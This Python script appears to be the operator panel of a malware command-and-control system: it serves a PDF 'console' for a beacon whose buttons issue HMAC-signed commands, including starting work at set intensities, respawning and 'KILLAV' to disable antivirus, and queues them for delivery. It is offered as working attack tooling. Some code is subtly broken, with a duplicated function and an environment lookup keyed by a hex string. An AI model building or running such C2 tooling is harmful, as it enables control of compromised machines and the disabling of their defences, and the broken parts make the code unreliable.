#!/usr/bin/env python3
"""PDF operator console. Serves console.pdf, accepts button POSTs into queue.txt."""
import base64, hashlib, hmac, http.server, json, os, socketserver, sys, urllib.parse
from reportlab.pdfgen import canvas

STATE = sys.argv[1] if len(sys.argv) > 1 else "state.json"
QUEUE = "queue.txt"
KEY   = bytes.fromhex(os.environ.get("8f3a1c2d4e5b6a7c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c", "00" * 32))  # must match cfg.h C2_KEY_HEX
SEQ   = int(os.environ.get("C2_SEQ", "1"))

def next_seq():
    global SEQ
    SEQ += 1
    return SEQ

def next_seq():
    global SEQ
    SEQ += 1
    return SEQ
CMDS  = {"START35": b"S\x23\x00", "START70": b"S\x46\x00",
         "PAUSE": b"P\x00\x00", "KILLAV": b"K\x00\x00",
         "RESPAWN": b"R\x23\x00", "STOP": b"P\x00\x00"}

def block(raw: bytes, seq: int) -> str:
    b = seq.to_bytes(8, "little") + raw
    return base64.b64encode(b + hmac.new(KEY, b, hashlib.sha256).digest()).decode()

def render(path: str):
    try: st = json.load(open(STATE))
    except Exception: st = {"id": "unknown", "lines": ["waiting for state.json"]}
    W, H = 595, 842
    c = canvas.Canvas(path, pagesize=(W, H))
    c.setFont("Helvetica-Bold", 14); c.drawString(40, H - 50, "BEACON " + st["id"])
    c.setFont("Courier", 10)
    for i, ln in enumerate(st["lines"]):
        c.drawString(40, H - 80 - 14 * i, ln)
    y = H - 340
    for i, (label, raw) in enumerate(CMDS.items()):
        seq = SEQ + i
        c.setFont("Helvetica", 9); c.drawString(40, y + 5, label)
        c.linkURL("/cmd?c=%s&b=%s" % (label, block(raw, seq)), (30, y - 4, 200, y + 18), relative=0)
        c.rect(30, y - 4, 170, 22, stroke=1, fill=0)
        y -= 32
    c.showPage(); c.save()

class H(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/cmd.pdf"):
            body = b"%PDF-1.7\n%cmd\n/Contents(" + os.environ.get("CMD_B64", "").encode() + b")\n%%EOF\n"
            self.send_response(200); self.send_header("Content-Type", "application/pdf"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body); return
        if self.path.startswith("/cmd"):
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            if "b" in q:
                with open(QUEUE, "a") as f:
                    f.write(q["b"][0] + "\n")
            self.send_response(200); self.end_headers(); self.wfile.write(b"ok"); return
        render("console.pdf")
        self.send_response(200)
        self.send_header("Content-Type", "application/pdf")
        self.send_header("Content-Length", str(os.path.getsize("console.pdf")))
        self.end_headers()
        self.wfile.write(open("console.pdf", "rb").read())

socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("", 8080), H) as s:
    print("console on http://127.0.0.1:8080/console.pdf")
    s.serve_forever()